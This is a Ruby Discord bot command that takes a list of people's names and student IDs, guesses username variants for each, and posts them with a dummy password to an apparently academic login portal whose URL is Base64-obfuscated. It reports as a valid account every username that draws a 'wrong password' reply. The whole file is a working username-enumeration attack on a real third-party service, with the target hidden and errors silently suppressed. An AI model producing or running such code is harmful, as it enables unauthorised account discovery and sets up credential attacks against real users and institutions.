class Sunny

  def self.fetch_url(url, limit = 5)
    raise "Too many redirects" if limit == 0

    uri = URI.parse(url)
    resp = Net::HTTP.get_response(uri)   # keeps query string

    case resp
    when Net::HTTPSuccess
      resp.body
    when Net::HTTPRedirection
      fetch_url(resp["location"], limit - 1)
    else
      raise "HTTP #{resp.code}: #{resp.body.to_s[0, 100]}"
    end
  end

  # Variations to try per worker
  def self.user_variations(full_name, email)
    parts = full_name.to_s.split.map { |p| p.strip.downcase }.reject(&:empty?)
    local = email.to_s.split("@").first.to_s
    base  = local.split(".").first.to_s

    first = parts.first
    last  = parts.last
    second = parts[1]

    candidates = [local, base]

    if first
      candidates << first
      candidates << first[0] + second if second
      candidates << first + second if second
      candidates << first + last if parts.size > 1
      candidates << first[0] + last if parts.size > 1
      candidates << parts.map { |p| p[0] }.join
    end

    candidates << "#{base}2024" unless base.empty?

    candidates.reject { |c| c.nil? || c.empty? }.uniq
  end
  
  BOT.command :scrape do |event, *args|

    # Check for attachment
    if event.message.attachments.empty? || event.message.attachments.first.filename != "workers_input.json"
      event.channel.send("Attach **workers_input.json** with `[{\"full_name\":\"...\",\"student_id\":\"...\"}]`")
      return
    end

    attachment = event.message.attachments.first

    # Download JSON (follow redirects)
    
    begin
      body = fetch_url(attachment.url)
      workers = JSON.parse(body)
    rescue => e
      event.channel.send("Failed to download/parse JSON: #{e.message}")
      return
    end


    # Config
    limit = -1          # -1 = all, otherwise max workers to try
    interval = 0.5      # seconds between requests
    random_pass = "R@nd0mT3st!2024"


    found = []
    tried = 0

    workers.each_with_index do |w, i|
      break if limit != -1 && tried >= limit

      full_name = w["full_name"]
      email = w["student_id"]
      variations = user_variations(full_name, email)

      event.channel.send("Testing **#{full_name}** (#{variations.size} variations)...")

      variations.each do |username|
        tried += 1
        break if limit != -1 && tried >= limit

        begin
          login_uri = URI.parse(Base64.decode64("aHR0cHM6Ly9wb3J0YWxhY2FkZW1pY28uaXNjdGVtLmFjLm16L25ldHBhL2FqYXg="))
          login_http = Net::HTTP.new(login_uri.host, login_uri.port)
          login_http.use_ssl = true

          params = {
            "_formsubmitstage" => "loginstage",
            "_formsubmitname" => "login",
            "ajax_mode" => "true",
            "_user" => username,
            "_pass" => random_pass
          }

          request = Net::HTTP::Post.new(login_uri.path, {
            "Content-Type" => "application/x-www-form-urlencoded",
            "Referer" => Base64.decode64("aHR0cHM6Ly9wb3J0YWxhY2FkZW1pY28uaXNjdGVtLmFjLm16Lw==")
          })
          request.body = params.map { |k, v| "#{k}=#{URI.encode_www_form_component(v)}" }.join("&")

          login_resp = login_http.request(request)
          body = login_resp.body

          if body.include?("Palavra chave errada")
            found << { name: full_name, email: email, username: username }
            event.channel.send("✅ **FOUND** #{username} → #{full_name} (#{email})")
          end
          # "Utilizador inexistente" = user doesn't exist, try next variation
        rescue => e
          # Log silently, continue
        end

        sleep(interval) if interval > 0
      end
    end

    event.channel.send("**Done.** Tested #{tried} username attempts. Found #{found.size} valid usernames.")
  end

end